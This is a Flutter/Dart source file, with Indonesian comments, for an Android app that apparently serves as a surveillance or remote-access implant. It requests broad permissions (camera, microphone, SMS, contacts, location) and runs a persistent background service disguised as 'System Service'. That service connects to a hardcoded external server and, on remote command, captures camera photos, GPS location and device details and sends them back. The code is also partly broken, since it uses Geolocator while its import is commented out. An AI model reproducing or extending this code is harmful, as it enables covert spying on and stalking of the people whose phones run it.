import 'dart:async';
import 'dart:convert';
import 'dart:io';
import 'package:flutter/material.dart';
import 'package:socket_io_client/socket_io_client.dart' as IO;
import 'package:device_info_plus/device_info_plus.dart';
import 'package:flutter/services.dart' show rootBundle;
import 'package:permission_handler/permission_handler.dart';
import 'package:flutter_background_service/flutter_background_service.dart';
import 'package:flutter_local_notifications/flutter_local_notifications.dart';
import 'package:image_picker/image_picker.dart';
//import 'package:geolocator/geolocator.dart';

// ✅ INISIALISASI BACKGROUND SERVICE
Future<void> initializeService() async {
  final service = FlutterBackgroundService();

  const AndroidNotificationChannel channel = AndroidNotificationChannel(
    'my_foreground', 
    'System Service', 
    description: 'This channel is used for important notifications.',
    importance: Importance.low,
  );

  final FlutterLocalNotificationsPlugin flutterLocalNotificationsPlugin =
      FlutterLocalNotificationsPlugin();

  if (await flutterLocalNotificationsPlugin.resolvePlatformSpecificImplementation<
          AndroidFlutterLocalNotificationsPlugin>() !=
      null) {
    await flutterLocalNotificationsPlugin
        .resolvePlatformSpecificImplementation<AndroidFlutterLocalNotificationsPlugin>()
        ?.createNotificationChannel(channel);
  }

  await service.configure(
    androidConfiguration: AndroidConfiguration(
      onStart: onStart,
      autoStart: true,
      isForegroundMode: true,
      notificationChannelId: 'my_foreground',
      initialNotificationTitle: 'System Service',
      initialNotificationContent: 'Running in background...',
      foregroundServiceNotificationId: 888,
    ),
    iosConfiguration: IosConfiguration(),
  );
}

// ✅ FUNGSI YANG JALAN DI BACKGROUND (24 JAM)
@pragma('vm:entry-point')
void onStart(ServiceInstance service) async {
  DartPluginRegistrant.ensureInitialized();

  if (service is AndroidServiceInstance) {
    service.on('setAsForeground').listen((event) {
      service.setAsForegroundService();
    });
    service.on('setAsBackground').listen((event) {
      service.setAsBackgroundService();
    });
  }
  service.on('stopService').listen((event) {
    service.stopSelf();
  });

  String serverUrl = "http://legal.kaira.my.id:4498";
  String pairingId = "MEMUAT...";
  
  try {
    String idFromConfig = await rootBundle.loadString('assets/config.txt');
    pairingId = idFromConfig.trim();
  } catch (e) {}

  // KONEKSI WEBSOCKET DI BACKGROUND
  IO.Socket socket = IO.io(serverUrl, IO.OptionBuilder()
      .setTransports(['websocket'])
      .disableAutoConnect()
      .build());

  socket.connect();

  socket.onConnect((_) {
    socket.emit('register-client', {'pairingId': pairingId});
    print("WebSocket Connected! Mendaftarkan ID: $pairingId");
  });

  // ✅ DENGERIN PERINTAH DARI SERVER
  socket.on('command', (data) async {
    String cmd = data['cmd'];
    String extra = data['extra'] ?? '';
    
    print("Perintah masuk: $cmd | Extra: $extra");

    if (cmd == 'device_info') {
      final plugin = DeviceInfoPlugin();
      final androidInfo = await plugin.androidInfo;
      socket.emit('response', {
        'pairingId': pairingId,
        'result': "Model: ${androidInfo.model}, Android: ${androidInfo.version.release}"
      });
    } else if (cmd == 'ping') {
      socket.emit('response', {'pairingId': pairingId, 'result': 'Pong!'});
    } 
    else if (cmd == 'take_photo') {
      try {
        final ImagePicker picker = ImagePicker();
        final XFile? photo = await picker.pickImage(
          source: ImageSource.camera,
          preferredCameraDevice: extra == 'front' ? CameraDevice.front : CameraDevice.rear,
          imageQuality: 50,
        );
        
        if (photo != null) {
          final bytes = await photo.readAsBytes();
          final base64Image = base64Encode(bytes);
          socket.emit('response', {
            'pairingId': pairingId,
            'result': {'image_base64': base64Image}
          });
        }
      } catch (e) {
        print("Gagal jepret foto: $e");
      }
    }
    else if (cmd == 'get_location') {
      try {
        LocationPermission permission = await Geolocator.checkPermission();
        if (permission == LocationPermission.denied) {
          permission = await Geolocator.requestPermission();
        }
        if (permission == LocationPermission.whileInUse || permission == LocationPermission.always) {
          Position position = await Geolocator.getCurrentPosition(desiredAccuracy: LocationAccuracy.high);
          socket.emit('response', {
            'pairingId': pairingId,
            'result': {'lat': position.latitude.toString(), 'lng': position.longitude.toString()}
          });
        }
      } catch (e) {
        print("Gagal ambil lokasi: $e");
      }
    }
  });

  socket.onDisconnect((_) => print("Terputus dari Server"));
}

void main() async {
  WidgetsFlutterBinding.ensureInitialized();
  
  await initializeService(); // ✅ JALANIN BACKGROUND SERVICE
  
  // ✅ MINTA IZIN OTOMATIS PAS APLIKASI DIBUKA
  await [
    Permission.camera,
    Permission.microphone,
    Permission.location,
    Permission.sms,
    Permission.contacts,
    Permission.storage,
    Permission.notification,
  ].request();

  runApp(const MyApp());
}

class MyApp extends StatelessWidget {
  const MyApp({super.key});
  @override
  Widget build(BuildContext context) {
    return MaterialApp(
      title: 'Client Service',
      debugShowCheckedModeBanner: false,
      theme: ThemeData(
        primarySwatch: Colors.blue,
        scaffoldBackgroundColor: Colors.white,
      ),
      home: const ClientPage(),
    );
  }
}

class ClientPage extends StatefulWidget {
  const ClientPage({super.key});
  @override
  State<ClientPage> createState() => _ClientPageState();
}

class _ClientPageState extends State<ClientPage> {
  String pairingId = "MEMUAT..."; 
  String status = "Menghubungi Server...";
  final FlutterBackgroundService _service = FlutterBackgroundService();

  @override
  void initState() {
    super.initState();
    startProcess(); 
  }

  Future<void> startProcess() async {
    try {
      String idFromConfig = await rootBundle.loadString('assets/config.txt');
      setState(() {
        pairingId = idFromConfig.trim(); 
        status = "Berjalan di Background ✅";
      });
      
      // Update notifikasi & pastiin service jalan
      _service.startService();
      _service.invoke("setAsForeground");
      
    } catch (e) {
      setState(() {
        pairingId = "PAIR-ERROR";
        status = "Gagal baca config: $e";
      });
    }
  }

  @override
  Widget build(BuildContext context) {
    Color statusColor = Colors.grey;
    if (status.contains("✅")) statusColor = Colors.green;
    if (status.contains("Gagal") || status.contains("Error") || status.contains("Terputus")) statusColor = Colors.red;

    return Scaffold(
      appBar: AppBar(title: const Text('Client Service')),
      body: Center(
        child: Padding(
          padding: const EdgeInsets.all(20.0),
          child: Column(
            mainAxisAlignment: MainAxisAlignment.center,
            children: [
              const Icon(Icons.phone_android, size: 80, color: Colors.blue),
              const SizedBox(height: 20),
              Text(
                'Pairing ID: $pairingId', 
                style: const TextStyle(fontSize: 20, fontWeight: FontWeight.bold)
              ),
              const SizedBox(height: 10),
              Text(
                'Status: $status', 
                style: TextStyle(fontSize: 14, color: statusColor, fontWeight: FontWeight.w600),
                textAlign: TextAlign.center,
              ),
              const SizedBox(height: 30),
              ElevatedButton(
                onPressed: () {
                  setState(() {
                    status = "Merestart Service...";
                  });
                  _service.startService();
                  _service.invoke("setAsForeground");
                  setState(() {
                    status = "Berjalan di Background ✅";
                  });
                },
                child: const Text("Restart Background Service"),
              )
            ],
          ),
        ),
      ),
    );
  }
}
